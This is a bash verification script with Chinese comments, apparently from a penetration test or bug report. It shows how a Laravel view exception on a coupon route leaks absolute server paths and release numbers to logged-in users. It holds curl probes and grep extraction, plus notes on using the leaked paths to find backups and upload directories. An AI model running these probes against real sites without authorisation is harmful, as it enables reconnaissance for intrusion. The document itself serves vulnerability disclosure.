#!/usr/bin/env bash
# =============================================================================
# Laravel 视图异常未捕获：500 响应体把源站绝对路径 + 站点内部目录名 + releases 发布编号回显给登录用户
# =============================================================================
# 前置条件
#   1) 一个可自助注册的普通账号及其会话（Cookie: <session_name> / XSRF-TOKEN）
#   2) 触发点是一个"会炸"的业务路由：本案例为优惠券列表 /ticket_coupon/coupons
#      （Ticket 插件已安装但视图层渲染崩溃：Cannot end a section without first starting one）
#
# 判据（同时成立）
#   a) HTTP 500，content-type 为 JSON 或 text/html；
#   b) 响应体含服务端文件系统绝对路径（如 /www/wwwroot/<站点内部目录>/releases/<N>/plugins/.../xxx.blade.php）；
#   c) 同一路由加上 Accept: application/json 与 X-Requested-With: XMLHttpRequest 后，
#      返回 {"code":500,"message":"...(View: <绝对路径>)"}，路径逐字出现；
#   d) 不含 stack trace（APP_DEBUG=false），说明暴露面仅限 message 里的路径与发布编号。
#
# 常见失败原因
#   * 返回 200 正常页面        -> 该账号视图没崩（券列表为空时可能不触发），换参数/换账号再试
#   * 返回 302 到登录页        -> 会话失效，重新登录拿 Cookie
#   * 500 但 message 被替换成通用文案 -> 框架已配置异常脱敏，本结论不成立
#
# 这个路径/发布编号能干什么
#   * 定位内部目录命名与 releases/<N> 编号 -> 按 release 号找同版本源码/配置、猜备份文件与上传目录
#   * 判定插件是否安装、哪个版本的插件目录结构
# =============================================================================
set -u
BASE="${BASE:-https://<host>}"
JAR="${JAR:-cj.txt}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PATH_="${PATH_:-/ticket_coupon/coupons}"   # 换成目标上会触发视图异常的业务路由

echo "== [1] 基线：普通访问（可能返回整页 Laravel 500 错误页） =="
curl -sk -b "$JAR" -A "$UA" -o /tmp/hc_base.html -w 'HTTP %{http_code}  size=%{size_download}\n' "$BASE$PATH_"
grep -oiE '/[a-z0-9_./-]*wwwroot[a-z0-9_./-]*\.blade\.php' /tmp/hc_base.html | head -3

echo "== [2] 主判据：AJAX/JSON 变体，路径在 message 里逐字回显 =="
curl -sk -b "$JAR" -A "$UA" -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -o - -w '\nHTTP %{http_code}\n' "$BASE$PATH_"

echo "== [3] 抽取判据字段 =="
# python3 -c "import re,sys;print(re.findall(r'/(?:[\\w.@-]+/)*[\\w.@-]+\\.blade\\.php', open('/tmp/hc.json').read()))"